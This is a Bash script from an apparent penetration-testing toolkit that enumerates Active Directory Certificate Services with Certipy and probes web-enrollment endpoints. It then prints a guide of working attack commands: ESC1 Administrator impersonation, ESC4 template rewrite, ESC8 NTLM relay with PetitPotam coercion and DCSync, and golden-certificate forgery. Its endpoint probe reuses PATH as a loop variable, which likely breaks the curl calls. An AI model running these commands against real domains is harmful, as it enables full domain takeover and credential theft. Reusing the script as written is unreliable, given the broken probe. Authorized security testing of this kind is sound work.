#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - ADCS (Active Directory Certificate Services) Audit & Exploitation
#
# Usage:
#   ./adcs_audit.sh <DC_IP> <DOMAIN> [USER] [PASS/HASH] [OUTPUT_DIR]
#
# Examples:
#   ./adcs_audit.sh 10.10.10.10 corp.local
#   ./adcs_audit.sh 10.10.10.10 corp.local john 'P@ssw0rd'
#   ./adcs_audit.sh 10.10.10.10 corp.local admin "-hashes :aad3b435..."
#
# NOTE: PASS_OR_HASH is positional argument #4 - when passing a hash,
# the "-hashes :NTLM_HASH" (or bare ":NTLM_HASH") text MUST be a single
# quoted argument. Left unquoted, the shell splits it into two words,
# so $4 becomes just "-hashes" (losing the hash) and $5 - meant to be
# the output directory - gets clobbered with the hash string instead.
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

DC_IP="${1:-}"
DOMAIN="${2:-}"
USER="${3:-}"
AUTH="${4:-}"
OUT="${5:-/tmp/adcs_$(date +%s)}"

if [[ -z "$DC_IP" || -z "$DOMAIN" ]]; then
    echo "Usage: $0 <DC_IP> <DOMAIN> [USER] [PASS_OR_HASH] [OUTPUT_DIR]"
    echo "  Example: $0 10.10.10.10 corp.local"
    echo "  Example: $0 10.10.10.10 corp.local lowpriv 'Password123'"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║      ACTIVE DIRECTORY CERTIFICATE SERVICES (ADCS) AUDIT  ║"
echo "║   Certipy | ESC1 - ESC13 | PKINIT | Golden Certificates  ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "DC IP   : $DC_IP"
echo "Domain  : $DOMAIN"
echo "User    : ${USER:-<anonymous>}"
echo "Output  : $OUT"
echo

HAS_CERTIPY=$(command -v certipy >/dev/null 2>&1 && echo "yes" || echo "no")

# ─────────────────────────────────────────────
# 1. ADCS Discovery & Vulnerability Scan
# ─────────────────────────────────────────────
label "1. ADCS ENUMERATION (CERTIPY)"

if [[ "$HAS_CERTIPY" == "yes" && -n "$USER" ]]; then
    info "Running Certipy find to audit vulnerable certificate templates..."
    
    if [[ "$AUTH" == -hashes* || "$AUTH" == :* ]]; then
        certipy find \
            -u "${USER}@${DOMAIN}" \
            -hashes "${AUTH#-hashes }" \
            -dc-ip "$DC_IP" \
            -vulnerable \
            -output "$OUT/certipy_audit" 2>/dev/null
    else
        certipy find \
            -u "${USER}@${DOMAIN}" \
            -p "$AUTH" \
            -dc-ip "$DC_IP" \
            -vulnerable \
            -output "$OUT/certipy_audit" 2>/dev/null
    fi

    if [[ -f "$OUT/certipy_audit.txt" ]]; then
        ok "Certipy audit completed → $OUT/certipy_audit.txt"
        
        # Check for ESC vulnerabilities
        if grep -qiE '\[!\] Vulnerabilities' "$OUT/certipy_audit.txt"; then
            hit "VULNERABLE CERTIFICATE TEMPLATES FOUND!"
            grep -A 10 -iE '\[!\] Vulnerabilities|Template Name' "$OUT/certipy_audit.txt" | head -n 30
        fi
    fi
else
    warn "certipy not found or no credentials supplied."
    info "Install certipy: pip3 install certipy-ad"
fi

# ─────────────────────────────────────────────
# 2. ADCS HTTP Web Enrollment Endpoint Discovery
# ─────────────────────────────────────────────
label "2. ADCS HTTP WEB ENROLLMENT ENDPOINT DISCOVERY"
info "Probing DC / CA server for HTTP NTLM relayable endpoints (/certsrv, /certenroll)..."

for PATH in "/certsrv/" "/certsrv/mscep/" "/certprov/" "/certenroll/"; do
    URL="http://${DC_IP}${PATH}"
    CODE=$(curl -sk -o /dev/null -w "%{http_code}" "$URL" 2>/dev/null)
    if [[ "$CODE" =~ ^(401|200|302)$ ]]; then
        hit "Active ADCS Web Enrollment Found: $URL (HTTP $CODE)"
        echo "  → Vulnerable to NTLM Relay (ESC8) if PetitPotam/PrinterBug is coerced!"
    else
        info "Probed $URL (HTTP $CODE)"
    fi
done
echo

# ─────────────────────────────────────────────
# 3. ESC Attack Vector Reference & Exploitation
# ─────────────────────────────────────────────
label "3. ADCS ESC EXPLOITATION COMMAND GUIDE"

cat << 'ADCSREF'
  [ESC1] Client Authentication + Enrollee Supplies Subject (SAN):
    # 1. Request certificate impersonating Domain Administrator:
    certipy req -u user@corp.local -p 'Pass123' -ca 'CORP-CA' -template 'VulnerableTemplate' -upn Administrator@corp.local -dc-ip 10.10.10.10
    # 2. Authenticate via PKINIT to obtain Administrator NTLM hash & TGT:
    certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10

  [ESC4] Vulnerable Certificate Template Access Control (Write DACL):
    # Overwrite template permissions to make it vulnerable to ESC1:
    certipy template -u user@corp.local -p 'Pass123' -template 'TargetTemplate' -save-old -dc-ip 10.10.10.10
    # Exploit as ESC1, then restore original configuration:
    certipy template -u user@corp.local -p 'Pass123' -template 'TargetTemplate' -configuration TargetTemplate.json

  [ESC8] NTLM Relay to ADCS HTTP Endpoints (PetitPotam / PrinterBug):
    # 1. Start ntlmrelayx targeting CA web enrollment:
    ntlmrelayx.py -t http://CA_IP/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
    # 2. Coerce Domain Controller authentication:
    python3 PetitPotam.py KALI_IP DC_IP
    # 3. Extract DC machine certificate base64 -> authenticate via PKINIT:
    certipy auth -pfx dc01.pfx -dc-ip DC_IP
    # 4. Perform DCSync with the obtained DC NTLM hash!

  [Golden Certificates] Compromised CA Private Key:
    # Forge valid certificates for ANY domain user without contacting CA:
    certipy forge -ca-pfx ca.pfx -upn Administrator@corp.local -subject 'CN=Administrator,CN=Users,DC=corp,DC=local'
    certipy auth -pfx administrator_forged.pfx -dc-ip DC_IP
ADCSREF

echo
ok "ADCS audit guide and scan completed → $OUT"
